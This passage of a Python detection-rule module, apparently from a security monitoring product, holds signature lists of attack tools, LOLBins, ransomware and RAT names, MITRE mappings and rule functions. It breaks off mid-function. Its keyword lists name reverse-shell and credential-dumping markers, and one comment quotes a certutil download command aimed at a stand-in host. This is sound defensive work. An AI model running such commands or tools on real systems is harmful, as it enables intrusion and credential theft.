import re
from dataclasses import dataclass
from typing import Optional
from app.api.schemas.common import EventSchema
from app.core.severity import (
    SEV_LOW, SEV_MEDIUM, SEV_HIGH, SEV_CRITICAL,
)

# Default di RuleResult.confidence: usato come sentinel da stamp_result per
# distinguere "la regola non ha pesato il contesto" da "l'ha pesato lei".
_DEFAULT_CONFIDENCE = "medium"


@dataclass
class RuleResult:
    triggered: bool
    severity: str = SEV_LOW
    description: str = ""
    mitre_tactic_id: Optional[str] = None
    mitre_tactic: Optional[str] = None
    mitre_technique_id: Optional[str] = None
    mitre_technique: Optional[str] = None
    # M4 Fase 5: identità e confidenza SEPARATA dalla severity.
    rule_id: str = "custom"
    version: str = "1.0"
    confidence: str = _DEFAULT_CONFIDENCE

@dataclass
class StaticRule:
    name: str
    severity: str
    description: str
    mitre_tactic: str
    mitre_technique: str
    mitre_technique_id: str
    fn: callable
    mitre_tactic_id: Optional[str] = None
    # M4 Fase 5: identificatore stabile + versione + confidenza.
    rule_id: str = ""
    version: str = "1.0"
    confidence: str = "medium"
    # Fase 5: eccezioni e allowlist documentate per ogni detection (spiegabilità SOC).
    exceptions: tuple = ()
    allowlist: tuple = ()
    # Catalogo arricchito: sottotecnica MITRE, condizioni verificabili,
    # note falsi positivi e casi di test positivi/negativi documentati.
    sub_technique: str = ""
    conditions: tuple = ()
    false_positive_notes: str = ""
    test_cases: tuple = ()

# ═══════════════════════════════════════════════════════════════════
#  EXPANDED THREAT SIGNATURES (200+ entries across categories)
# ═══════════════════════════════════════════════════════════════════

# — Credential dumping / password recovery
CREDENTIAL_TOOLS = {
    "mimikatz.exe", "mimikatz", "sekurlsa", "logonpasswords", "wce.exe", "fgdump.exe", "pwdump.exe",
    "gsecdump.exe", "lsadump.exe", "procdump.exe", "samdump2",
    "cachedump.exe", "creddump", "creddump7", "creddump8",
    "quarkspwdump.exe", "pwddump", "pwdump7.exe", "pwdump8.exe",
    "dcdiag.exe", "ntdsutil.exe", "dsamain.exe",
    # `vssadmin.exe` NON e' un tool di credential dumping: e' lo strumento
    # amministrativo delle shadow copy, e `vssadmin list shadows` e' una
    # normale verifica di backup. La distruzione delle shadow copy resta
    # coperta da S021 sugli argomenti (`delete shadows`), che e' l'azione
    # malevola vera. Averlo qui produceva un CRITICAL su ogni controllo
    # legittimo (falso positivo misurato nella simulazione 4.3).
    "secretsdump.py", "impacket-secretsdump", "lsassy",
    "spraykatz", "kerbrute", "kerberoast", "asreproast",
    "ruby_smb", "crackmapexec", "netripper", "katz.exe",
    "lazagne.exe", "lazagne", "browserpass", "webpass",
    "mailpassview", "networkpassview", "chromepass", "iepassview",
    "protectedstorage", "dpapi", "sharpdpapi", "donpapi",
}

# — Network reconnaissance / scanning
SCANNER_TOOLS = {
    "nmap", "nmap.exe", "masscan", "masscan.exe", "zmap", "zmap.exe",
    "rustscan", "naabu", "naabu.exe", "unicornscan",
    "angryip", "advanced_port_scanner", "netscan",
    "zenmap", "p0f", "amass", "subfinder", "httpx",
    "gobuster", "dirb", "wfuzz", "ffuf", "dirbuster",
}

# — Exploitation / C2 frameworks
EXPLOIT_TOOLS = {
    "msfconsole", "msf", "msfvenom", "metasploit", "msfcli",
    "cobalt_strike", "beacon.exe", "cs_beacon", "teamserver",
    "meterpreter", "shellcode", "payload.exe",
    "sliver", "sliver-server", "sliver-client",
    "havoc", "havoc_c2", "mythic", "apfell", "poseidon",
    "bruteratel", "brute_ratel", "covenant", "grunt",
    "empire", "powershellempire", "starkiller",
    "pwn", "pwntools", "exploit.exe", "shellter",
    "veil", "veil-evasion", "shellter.exe",
    "encoder.exe", "av_evasion", "pe_to_shellcode",
    "donut", "donut.exe", "scrobj", "sctobjs",
}

# — Post-exploitation / lateral movement
# NOTA (audit FP): gli strumenti di amministrazione remota legittimi (ssh,
# putty, mstsc/rdp, freerdp) NON stanno qui: per il solo nome non sono mai
# indicatori di attacco — ssh.exe firmato da System32 veniva etichettato
# "malware" CRITICAL. Stanno in REMOTE_ADMIN_TOOLS e vengono coperti dal
# contesto (regola network tool, path, parent).
POST_EXPLOIT_TOOLS = {
    "psexec.exe", "psexec64.exe", "psexecsvc.exe",
    "wmiexec", "wmiexec.exe",
    # wmic.exe e' un binario amministrativo integrato in Windows: da solo
    # (es. `wmic OS GET SystemDrive`) non e' un attack tool. L'abuso resta
    # coperto da rule_known_attack_tool con i marker WMI qui sotto e da
    # S021 per shadowcopy delete; il vecchio match sul solo nome produceva
    # un CRITICAL su query WMI legittime nel replay reale 2026-12-19.
    "smbexec", "smbexec.py", "smbexec.exe",
    "atexec", "atexec.py", "atexec.exe",
    "dcomexec", "dcomexec.py",
    "impacket", "impacket.exe", "impacket_smb",
    "remcom", "pth-winexe", "winexe",
    "evil-winrm", "evil_winrm", "winrm.vbs",
}

# Amministrazione remota legittima: nome solo = innocuo, il giudizio lo danno
# path/parent/command_line. Esclusa dal matching "known attack tool".
REMOTE_ADMIN_TOOLS = {
    "putty.exe", "plink.exe", "ssh.exe", "ssh", "sshd", "sshd.exe",
    "mstsc.exe", "mstsc", "xfreerdp", "freerdp", "remmina",
}

# — Living-off-the-land binaries (LOLBins)
LOLBINS = {
    "rundll32.exe", "regsvr32.exe", "mshta.exe",
    "certutil.exe", "bitsadmin.exe", "cscript.exe", "wscript.exe",
    "powershell.exe", "powershell", "pwsh.exe", "pwsh",
    "cmd.exe", "sh", "bash", "zsh",
    "wmic.exe", "mmc.exe", "msiexec.exe",
    "reg.exe", "schtasks.exe", "sc.exe",
    "net.exe", "net1.exe", "nslookup.exe",
    "arp.exe", "route.exe", "tracert.exe",
    "findstr.exe", "xcopy.exe", "robocopy.exe",
    "curl.exe", "curl", "wget", "wget.exe",
    "certreq.exe", "esentutl.exe", "expand.exe",
    "extract.exe", "makecab.exe", "pcalua.exe",
    "replace.exe", "syncappvpublishingserver.exe",
    "wevtutil.exe", "bcdedit.exe", "fsutil.exe",
}

# — Remote Access Trojans / Beacons
RAT_TOOLS = {
    "njrat", "njrat.exe", "bladabindi", "nanocore",
    "asyncrat", "asyncrat.exe", "darkrat", "darkcomet",
    "quasar", "quasarrat", "quasar.exe",
    "xhacker", "xhackerrat", "orcus", "orcusrat",
    "venomrat", "cybergater", "adwind", "jrat",
    "limewire", "blackshades", "poisonivy", "hvnc",
    "vnc", "tightvnc", "ultravnc", "realvnc",
    "teamviewer", "anydesk", "ammyy", "logmein",
    "screenconnect", "supremo", "remoteutilities",
    "beacon", "beacon.exe", "trojan", "backdoor",
    "agenttesla", "formbook", "lokibot", "azorult",
    "vidar", "raccoon", "raccoonstealer",
}

# — Ransomware families
RANSOMWARE = {
    "wannacry", "wanacry", "wana_decryptor",
    "badrabbit", "locky", "locker", "goldeneye",
    "notpetya", "petya", "mischa",
    "ryuk", "conti", "conti.exe", "revil", "sodinokibi",
    "darkside", "blackmatter", "hellokitty",
    "dearcry", "blackbasta", "royal", "play",
    "cryptolocker", "cryptowall", "cerber",
    "teslacrypt", "torrentlocker", "keRanger",
    "sam", "samas", "cryptXXX", "pcrypt",
    "jigsaw", "mole", "dmexe", "blc.exe",
    "encrypt.exe", "encryptor", "decrypt",
    "lockbit", "lockbit.exe",
}

# — Keyloggers / information stealers
INFO_STEALERS = {
    "keylog", "keylogger", "keylogger.exe",
    "refog", "actualkeylogger", "bestfreakeylogger",
    "pykeylog", "logkeys", "uberkey",
    "spyrix", "microkeylogger", "kidlogger",
    "revealer", "keystroke", "keystrokelogger",
    "clipboard", "clipboardlogger", "clipper",
    "screenshot", "screencapture", "screenlogger",
    "formgrabber", "formstealer", "webinject",
    "redline", "redlinestealer",
}

# — Defense evasion / AV bypass
EVASION_TOOLS = {
    "processhacker", "processhacker.exe",
    "procexp", "procexp.exe", "procmon.exe",
    "pchunter", "pchunter.exe", "powertool",
    "gmerexe", "gmerexe.exe", "rootkitrevealer",
    "hijackthis", "autoruns", "autoruns.exe",
    "tcpview", "tcpview.exe", "dbgview.exe",
    "x64dbg", "x32dbg", "ollydbg", "windbg",
    "ida", "idapro", "ghidra", "radare2", "rizin",
    "cheatengine", "cheatengine.exe",
    "scylla", "scylla.exe", "strongod",
    "protect", "protect.exe", "vmp", "vmprotect",
    "themida", "enigma", "asprotect", "upx",
    "packer", "packed", "crypted",
}

# — Script interpreters and LOL scripting
SCRIPT_INTERPRETERS = {
    "powershell.exe", "powershell", "pwsh.exe", "pwsh",
    "cmd.exe", "cmd", "wscript.exe", "cscript.exe",
    "mshta.exe", "rundll32.exe",
    "bash", "sh", "zsh", "dash", "ksh", "tcsh",
    "python", "python.exe", "python3", "python3.exe",
    "perl", "perl.exe", "ruby", "ruby.exe",
    "php", "php.exe", "php-cgi.exe",
    "node", "node.exe", "nodejs", "nodejs.exe",
    "javaw", "javaw.exe", "java.exe", "java",
    "lua", "lua.exe", "tclsh", "autoit3.exe",
    "powershell_ise.exe", "powershell_ise",
}

# Mapping MITRE specifico per interprete (niente T1059 generico dove esiste
# una sotto-tecnica o una tecnica LOLBin dedicata).
_INTERPRETER_MITRE = {
    "powershell.exe": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "powershell": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "pwsh.exe": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "pwsh": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "powershell_ise.exe": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "powershell_ise": ("TA0002", "Execution", "PowerShell", "T1059.001"),
    "cmd.exe": ("TA0002", "Execution", "Windows Command Shell", "T1059.003"),
    "cmd": ("TA0002", "Execution", "Windows Command Shell", "T1059.003"),
    "wscript.exe": ("TA0002", "Execution", "Visual Basic", "T1059.005"),
    "cscript.exe": ("TA0002", "Execution", "Visual Basic", "T1059.005"),
    "mshta.exe": ("TA0005", "Defense Evasion", "System Binary Proxy Execution: Mshta", "T1218.005"),
    "rundll32.exe": ("TA0005", "Defense Evasion", "System Binary Proxy Execution: Rundll32", "T1218.011"),
    "bash": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "sh": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "zsh": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "dash": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "ksh": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "tcsh": ("TA0002", "Execution", "Unix Shell", "T1059.004"),
    "python": ("TA0002", "Execution", "Python", "T1059.006"),
    "python.exe": ("TA0002", "Execution", "Python", "T1059.006"),
    "python3": ("TA0002", "Execution", "Python", "T1059.006"),
    "python3.exe": ("TA0002", "Execution", "Python", "T1059.006"),
    "node": ("TA0002", "Execution", "JavaScript", "T1059.007"),
    "node.exe": ("TA0002", "Execution", "JavaScript", "T1059.007"),
    "nodejs": ("TA0002", "Execution", "JavaScript", "T1059.007"),
    "nodejs.exe": ("TA0002", "Execution", "JavaScript", "T1059.007"),
}

# — Suspicious execution paths (expanded; audit: normalizzati a slash "/"
# perche' i sensori possono inviare "C:/Temp/x.exe"; niente wildcard "*"
# letterali e niente "~" non espanso: match per sottostringa semplice)
SUSPICIOUS_PATHS = {
    "/temp/", "/tmp/", "/appdata/local/temp/",
    "/downloads/", "/desktop/", "/cache/",
    "/recycle.bin/", "/$recycle.bin/",
    "/programdata/", "/appdata/roaming/",
    "/users/public/", "/perflogs/",
    "/windows/temp/",
    "/system32/tasks/", "/system32/spool/drivers/",
    "/system32/spool/servic/",
    "/var/tmp/", "/dev/shm/",  # nosec B108 - detection indicator, not a filesystem operation
    "/var/cache/", "/var/spool/", "/var/www/",
    "/.cache/", "/.local/share/trash/",
    "/run/user/", "/dev/pts/",
    "library/launchagents/", "library/launchdaemons/",
}

# — Desktop apps that shouldn't run as root/system
NON_ROOT_PROCESSES = {
    "chrome.exe", "firefox.exe", "notepad.exe", "calc.exe",
    "wordpad.exe", "mspaint.exe", "winword.exe", "excel.exe",
    "powerpnt.exe", "outlook.exe", "acrord32.exe", "acrord64.exe",
    "iexplore.exe", "msedge.exe", "opera.exe", "brave.exe",
    "spotify.exe", "discord.exe", "slack.exe", "teams.exe",
    "zoom.exe", "skype.exe", "thunderbird.exe",
}

# — Network tools (expanded)
NETWORK_TOOLS = {
    "wireshark.exe", "wireshark", "tshark", "tcpdump",
    "dumpcap", "ethereal",
    "netstat", "arp.exe", "arp", "route.exe",
    "curl.exe", "curl", "wget", "wget.exe",
    "nc.exe", "ncat.exe", "ncat", "netcat", "socat",
    "telnet.exe", "telnet", "ftp.exe", "ftp",
    "ssh.exe", "ssh", "sshd", "sshd.exe",
    "nslookup.exe", "nslookup", "dig", "host",
    "ping.exe", "ping", "tracert.exe", "tracert",
    "pathping.exe", "mtr", "iperf", "iperf3",
    "httpie", "http", "aria2c", "aria2",
    "nmap", "nmap.exe", "masscan", "zmap",
    "rustscan", "naabu",
}

# — Anomalous parent-child process pairs
# Format: (parent_name_substring, child_name_substring, severity, description, mitre)
SUSPICIOUS_PARENT_CHILD = [
    (("winword.exe", "word.exe", "excel.exe", "powerpnt.exe", "outlook.exe"),
     ("powershell", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe",
      "rundll32.exe", "sh", "bash", "python", "wmic.exe", "regsvr32.exe",
      "certutil.exe", "bitsadmin.exe"),
     SEV_CRITICAL, "Office process spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0002", "Execution", "User Execution", "T1204"),

    (("chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe",
      "iexplore.exe", "safari.exe", "safari"),
     ("powershell", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe",
      "sh", "bash", "python", "rundll32.exe"),
     SEV_HIGH, "Browser spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0002", "Execution", "User Execution", "T1204"),

    (("acrord32.exe", "acrord64.exe", "pdf", "reader", "foxit"),
     ("powershell", "cmd.exe", "wscript.exe", "mshta.exe",
      "sh", "bash", "python"),
     SEV_CRITICAL, "PDF reader spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0002", "Execution", "User Execution", "T1204"),

    (("outlook.exe", "thebat.exe", "thunderbird.exe", "mail"),
     ("powershell", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe",
      "sh", "bash"),
     SEV_CRITICAL, "Email client spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0002", "Execution", "User Execution", "T1204"),

    (("svchost.exe", "services.exe", "lsass.exe", "wininit.exe", "system",
      "winlogon.exe"),
     ("powershell", "cmd.exe", "wscript.exe", "cscript.exe",
      "sh", "bash", "python"),
     SEV_CRITICAL, "System process spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0004", "Privilege Escalation", "Process Injection", "T1055"),

    # Un browser che lancia un binario di SISTEMA e' la firma di un'iniezione o
    # di un process hollowing. Mancava del tutto: la batteria "difficile" ha
    # mostrato che `chrome.exe -> svchost.exe` non generava nulla, mentre il
    # ramo inverso (system -> interprete) era gia' coperto. `lsass.exe` sta a
    # parte perche' generarlo da un'app utente e' credenzial-theft, non
    # anomalia di lineage.
    (("chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe",
      "iexplore.exe", "winword.exe", "excel.exe", "powerpnt.exe",
      "acrord32.exe", "acrord64.exe", "outlook.exe"),
     ("lsass.exe",),
     SEV_CRITICAL, "User application spawning lsass.exe: '{parent}' -> '{child}'.",
     "TA0004", "Privilege Escalation", "Process Injection", "T1055"),

    (("chrome.exe", "msedge.exe", "firefox.exe", "opera.exe", "brave.exe",
      "iexplore.exe", "winword.exe", "excel.exe", "powerpnt.exe",
      "acrord32.exe", "acrord64.exe", "outlook.exe"),
     ("svchost.exe", "services.exe", "wininit.exe", "winlogon.exe",
      "csrss.exe", "smss.exe", "lsaiso.exe"),
     SEV_HIGH, "User application spawning a system process: '{parent}' -> '{child}'.",
     "TA0004", "Privilege Escalation", "Process Injection", "T1055"),

    # `cmd.exe` e `powershell` sono stati tolti da questa coppia: la
    # simulazione 4.3 ha misurato che `explorer.exe -> cmd.exe` e' il flusso
    # normale di Win+R, delle shortcut e degli script di login su un host
    # pulito (falso positivo). Restano i LOLBin che explorer non lancia per
    # uso ordinario; la command line sospetta resta coperta da S007/S009/S012
    # qualunque sia il processo padre.
    (("explorer.exe", "explorer"),
     ("wscript.exe", "mshta.exe", "regsvr32.exe", "rundll32.exe",
      "certutil.exe"),
     SEV_MEDIUM, "Explorer spawning LOLBin: '{parent}' -> '{child}'.",
     "TA0005", "Defense Evasion", "Signed Binary Proxy Execution", "T1218"),

    (("notepad.exe", "wordpad.exe", "mspaint.exe", "calc.exe"),
     ("powershell", "cmd.exe", "sh", "bash"),
     SEV_HIGH, "Utility process spawning script interpreter: '{parent}' -> '{child}'.",
     "TA0002", "Execution", "User Execution", "T1204"),
]

# — Known malware families (name substring match)
MALWARE_FAMILIES = [
    # Backdoors / Trojans
    ("lockbit", SEV_HIGH, "Possible LockBit ransomware detected: process name '{name}'.",
     "TA0040", "Impact", "T1486"),
    ("trojan", SEV_HIGH, "Possible trojan detected: process name '{name}'.",
     "TA0002", "Execution", "T1204"),
    ("backdoor", SEV_HIGH, "Possible backdoor detected: process name '{name}'.",
     "TA0002", "Execution", "T1204"),
    ("dropper", SEV_HIGH, "Possible dropper detected: process name '{name}'.",
     "TA0005", "Defense Evasion", "T1204"),
    ("downloader", SEV_HIGH, "Possible downloader detected: process name '{name}'.",
     "TA0011", "Command and Control", "T1105"),
    ("loader", SEV_MEDIUM, "Possible loader detected: process name '{name}'.",
     "TA0005", "Defense Evasion", "T1218"),
    ("worm", SEV_MEDIUM, "Possible worm detected: process name '{name}'.",
     "TA0008", "Lateral Movement", "T1210"),
    ("rootkit", SEV_HIGH, "Possible rootkit detected: process name '{name}'.",
     "TA0005", "Defense Evasion", "T1014"),
    ("spyware", SEV_MEDIUM, "Possible spyware detected: process name '{name}'.",
     "TA0009", "Collection", "T1056"),
    ("adware", SEV_LOW, "Possible adware detected: process name '{name}'.",
     "TA0009", "Collection", "T1056"),
    ("ransom", SEV_HIGH, "Possible ransomware detected: process name '{name}'.",
     "TA0040", "Impact", "T1486"),
    ("keylogger", SEV_HIGH, "Keylogger detected: process name '{name}'.",
     "TA0009", "Collection", "T1056"),
    ("miner", SEV_MEDIUM, "Possible cryptocurrency miner: process name '{name}'.",
     "TA0040", "Impact", "T1496"),
    ("coin", SEV_MEDIUM, "Possible cryptocurrency mining process: process name '{name}'.",
     "TA0040", "Impact", "T1496"),
    (" inject", SEV_HIGH, "Possible process injection indicator: process name '{name}'.",
     "TA0005", "Defense Evasion", "T1055"),
    ("injector", SEV_HIGH, "Process injector detected: process name '{name}'.",
     "TA0005", "Defense Evasion", "T1055"),
    ("steal", SEV_HIGH, "Possible information stealer: process name '{name}'.",
     "TA0009", "Collection", "T1056"),
    ("password", SEV_MEDIUM, "Password-related process: process name '{name}'.",
     "TA0006", "Credential Access", "T1003"),
]

# — Persistence locations (for process_path matching; slash-normalized)
PERSISTENCE_PATHS = {
    "/startup/", "/start menu/programs/startup/",
    "/system32/tasks/", "/system32/drivers/etc/",
    "/windows/system32/tasks/",
    "/appdata/roaming/microsoft/windows/start menu/programs/startup/",
    "/etc/init.d/", "/etc/systemd/system/",
    "/etc/cron.d/", "/etc/cron.hourly/", "/etc/cron.daily/",
    "/library/launchagents/", "/library/launchdaemons/",
    "library/launchagents/",
}

# — Encoded command patterns (expanded; audit: soglia {12,} non {20,}:
# payload brevi reali ("-e SQBuAHYAbwBrAGEAAAA=") passavano inosservati)
ENCODED_PATTERNS = [
    r'-(enc|encodedcommand|e)\s+[A-Za-z0-9+/]{12,}={0,2}',
    r'base64.+decode',
    r'frombase64string',
    r'-e\s+[A-Za-z0-9+/]{12,}={0,2}',
    r'iex\s*\(',
    r'invoke-expression',
    r'-ec\s+',
    r'frombase64',
    r'char\(\d+\)',
    r'\\x[0-9a-f]{2}',
]

# — High thread count threshold (possible injection indicator)
HIGH_THREAD_COUNT_THRESHOLD = 200

# — LOLBin in standard path: scatta solo con argomenti di download/esecuzione.
# (audit: certutil.exe legittimo in System32 non deve alertare da solo, ma
# `certutil -urlcache -split -f http://evil/x` si'.)
LOLBIN_SUSPICIOUS_ARGS = (
    "-urlcache", "-split", "-f http", "http://", "https://",
    "frombase64", "frombase64string", "invoke-expression", "iex(",
    "-encodedcommand", "-enc ", "-e ", "-ec ", "downloadstring",
    "webclient", "/transfer", "bitsadmin",
)

# Client di rete: l'URL e' il loro uso normale. Si allerta solo per
# trasferimento su file o piping verso una shell.
_NETWORK_CLIENT_LOLBINS = frozenset({"curl.exe", "curl", "wget.exe", "wget"})
_NETWORK_CLIENT_ABUSE_MARKERS = (
    "| bash", "| sh", "|bash", "|sh", "-outfile", "--output", "-o ",
    "-o/", "downloadstring", "invoke-expression", "frombase64", "-enc ",
    "-encodedcommand", "chmod +x",
)

# wmic e' dual-use: solo questi argomenti giustificano S001.
_WMIC_ABUSE_MARKERS = (
    "process call create", "/node:", "shadowcopy delete", "delete shadows",
    "call create",
)

# — Standard system locations (slash-normalized): un LOLBin o un nome
# simile-a-persistenza QUI da solo non basta per l'alert.
_STANDARD_SYSTEM_PATHS = (
    "/windows/system32/", "/windows/syswow64/", "/windows/",
    "/usr/bin/", "/bin/", "/sbin/", "/usr/sbin/",
    "/program files/", "/program files (x86)/",
)


def _norm_path(path: str | None) -> str:
    """Path normalizzato per il matching: backslash->slash + lowercase."""
    return (path or "").replace("\\", "/").lower()


def _in_standard_path(path: str | None) -> bool:
    return any(p in _norm_path(path) for p in _STANDARD_SYSTEM_PATHS)


def _lev(a: str, b: str) -> int:
    """Distanza di Levenshtein (stringhe corte: nomi processo)."""
    if a == b:
        return 0
    la, lb = len(a), len(b)
    if abs(la - lb) > 1:
        return 2
    prev = list(range(lb + 1))
    for i in range(1, la + 1):
        cur = [i] + [0] * lb
        for j in range(1, lb + 1):
            cur[j] = min(prev[j] + 1, cur[j - 1] + 1,
                         prev[j - 1] + (a[i - 1] != b[j - 1]))
        prev = cur
    return prev[lb]


# ═══════════════════════════════════════════════════════════════════
#  RULE FUNCTIONS
# ═══════════════════════════════════════════════════════════════════

def rule_known_attack_tool(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    name_noexe = name.replace(".exe", "").replace(".com", "").replace(".dll", "")
    combined = CREDENTIAL_TOOLS | SCANNER_TOOLS | EXPLOIT_TOOLS | POST_EXPLOIT_TOOLS | RAT_TOOLS | RANSOMWARE | EVASION_TOOLS | INFO_STEALERS
    combined_stems = {_stem(x) for x in combined}
    # Audit: il rename aggirava il match sul solo process_name. Si matcha
    # anche sul basename del path (binario rinominato) e sui token della
    # command_line (tool invocato con altro nome).
    candidates = {_stem(name), _stem(_base(event.process_path or ""))}
    if name in combined or name_noexe in combined or candidates & combined_stems:
        return RuleResult(
            triggered=True, severity=SEV_CRITICAL,
            description=f"Known attack tool / malware detected: '{event.process_name}'.",
            mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="User Execution",
            mitre_technique_id="T1204"
        )
    if event.command_line:
        cmd_lower = event.command_line.lower()
        # wmic: solo gli argomenti di abuso (lateral movement / distruzione)
        # sono un indicatore; `wmic OS GET ...` e' amministrazione normale.
        if ("wmic" in _stem(name) or re.search(r"\bwmic(?:\.exe)?\b", cmd_lower)) \
                and any(m in cmd_lower for m in _WMIC_ABUSE_MARKERS):
            return RuleResult(
                triggered=True, severity=SEV_CRITICAL,
                description=f"Known attack tool invoked via command line: '{event.process_name}'.",
                mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="User Execution",
                mitre_technique_id="T1204"
            )
        tokens = set(re.findall(r"[a-z0-9][a-z0-9_.\-]*", cmd_lower))
        if tokens & {t.lower() for t in combined}:
            return RuleResult(
                triggered=True, severity=SEV_CRITICAL,
                description=f"Known attack tool invoked via command line: '{event.process_name}'.",
                mitre_tactic_id="TA0002", mitre_tactic="Execution", mitre_technique="User Execution",
                mitre_technique_id="T1204"
            )
    return RuleResult(triggered=False)


def rule_suspicious_execution_path(event: EventSchema) -> RuleResult:
    if not event.process_path:
        return RuleResult(triggered=False)
    path_lower = _norm_path(event.process_path)
    for suspicious in SUSPICIOUS_PATHS:
        if suspicious in path_lower:
            # Un binario con firma valida (editore qualsiasi: OpenJS, curl Fdn,
            # Microsoft...) che gira da Downloads/Desktop e' evidenza debole
            # (installer legittimi, app portable, IDE): LOW, non HIGH. Il path
            # resta utente-scrivibile, quindi la regola non si zittisce: cambia
            # solo il peso. NON firmato da Downloads = HIGH.
            from app.services.detection_context import is_signed_verified
            trusted = is_signed_verified(event)
            return RuleResult(
                triggered=True,
                # Evidenza solo di path: non basta per HIGH senza un secondo
                # indicatore comportamentale (cap anche nel pipeline alert).
                severity=SEV_LOW if trusted else SEV_HIGH,
                confidence="low" if trusted else "medium",
                description=f"Process '{event.process_name}' executing from suspicious path: '{event.process_path}'.",
                mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion",
                mitre_technique="Masquerading: Match Legitimate Name or Location",
                mitre_technique_id="T1036.005"
            )
    return RuleResult(triggered=False)


# Un interprete su path di sistema che esegue un comando banale non e' un
# indicatore: su Linux non esiste una firma Authenticode da usare come
# contesto, quindi `bash -c ls` finiva in un alert MEDIUM per ogni comando di
# ogni host (5 falsi positivi su 10 casi benigni Linux nella simulazione 4.3).
# Sui path di sistema l'interprete allerta solo con un contesto di esecuzione
# sospetto; fuori dai path di sistema resta un indicatore pieno.
_STANDARD_INTERPRETER_PATHS = (
    "/usr/bin/", "/bin/", "/sbin/", "/usr/sbin/", "/usr/local/bin/",
)
# Windows: system32/syswow64 sono path standard; un interprete li' senza
# contesto sospetto non e' un alert (powershell.exe /? o cmd.exe vuoto).
_WINDOWS_INTERPRETER_PATH_MARKERS = ("/windows/system32/", "/windows/syswow64/")
# `-nop` non e' un indicatore: e' l'abbreviazione di -NoProfile, usata da
# script, update e agenti legittimi. Come sottostringa matchava anche
# -NoProfile e trasformava `powershell -NoProfile -Command Get-Date` in un
# alert S009 (falso positivo verificato con POST /rules/test su w3).
_INTERPRETER_SUSPICIOUS_CONTEXT = (
    "-enc", "-encodedcommand", "frombase64", "iex", "invoke-expression",
    "downloadstring", "downloadfile", "webclient", "-windowstyle hidden",
    "-w hidden", "/dev/tcp", "| bash", "| sh", "|bash", "|sh",
    "base64", "chmod +x", "curl ", "wget ", "mkfifo", "socat", "nc ",
    "eval ", "exec ", "reverse", "bind shell", "comsvcs.dll", "minidump",
)


def rule_script_interpreter_abuse(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    # S009 describes process execution. Network/DNS/file telemetry from a
    # legitimate interpreter (e.g. node.exe listening on loopback) must not
    # be classified as script-interpreter abuse.
    if str(getattr(event, "event_type", "") or "").upper() != "PROCESS_CREATED":
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    if name in SCRIPT_INTERPRETERS:
        path = _norm_path(event.process_path)
        cmd = (event.command_line or "").lower()
        standard_path = (
            path.startswith(_STANDARD_INTERPRETER_PATHS)
            or any(marker in path for marker in _WINDOWS_INTERPRETER_PATH_MARKERS)
            or _is_windows_store_pwsh_path(path)
            or _is_windows_user_python_path(path)
            or _is_windows_program_files_node_path(path)
        )
        if standard_path \
                and not any(m in cmd for m in _INTERPRETER_SUSPICIOUS_CONTEXT):
            return RuleResult(triggered=False)
        tactic_id, tactic, technique, technique_id = _INTERPRETER_MITRE.get(
            name,
            ("TA0002", "Execution", "Command and Scripting Interpreter", "T1059"),
        )
        return RuleResult(
            triggered=True, severity=SEV_MEDIUM,
            description=f"Script interpreter '{event.process_name}' detected.",
            mitre_tactic_id=tactic_id, mitre_tactic=tactic,
            mitre_technique=technique, mitre_technique_id=technique_id,
        )
    return RuleResult(triggered=False)


def rule_privilege_escalation(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower().strip()
    user = (event.user or "").lower().strip()
    is_privileged = user in {"root", "system", "nt authority\\system", "administrator", "nt authority\\local service", "nt authority\\network service"}
    is_desktop_app = name in NON_ROOT_PROCESSES
    if is_privileged and is_desktop_app:
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"Privilege escalation indicator: '{event.process_name}' running as '{event.user}'.",
            mitre_tactic_id="TA0004", mitre_tactic="Privilege Escalation", mitre_technique="Access Token Manipulation",
            mitre_technique_id="T1134"
        )
    return RuleResult(triggered=False)


def rule_double_extension(event: EventSchema) -> RuleResult:
    if not event.process_name:
        return RuleResult(triggered=False)
    name = event.process_name.lower()
    if re.search(r'\.(pdf|doc|docx|xls|xlsx|jpg|png|txt|rtf|ppt|pptx)\.(exe|bat|ps1|vbs|js|com|scr|pif|jar|wsf|hta)$', name):
        return RuleResult(
            triggered=True, severity=SEV_HIGH,
            description=f"Double extension detected in '{event.process_name}'.",
            mitre_tactic_id="TA0005", mitre_tactic="Defense Evasion", mitre_technique="Masquerading",
            mitre_technique_id="T1036"
        )
    return RuleResult(triggered=False)


def rule_encoded_command(event: EventSchema) -> RuleResult:
    # Audit: il payload encoded vive in command_line. Il fallback legacy sul
    # process_path considera solo gli argomenti dopo l'eseguibile, non le
    # directory: "...\Bin\x64\SamSM.exe" non e' un payload shell "\x64".
    cmd = (event.command_line or "").strip()
    if cmd:
        hay = cmd.lower()
    else:
        raw_path = event.process_path or ""
        legacy = re.search(
            r"\.(?:exe|com|bat|cmd|ps1|vbs|js|wsf|hta|dll)\s+(.+)$",
            raw_path, re.IGNORECASE,
        )
        if legacy:
            hay = legacy.group(1).lower()
        elif raw_path and "/" not in raw_path and "\\" not in raw_path:
            # Vecchi sensori: process_path contiene l'intera command line.
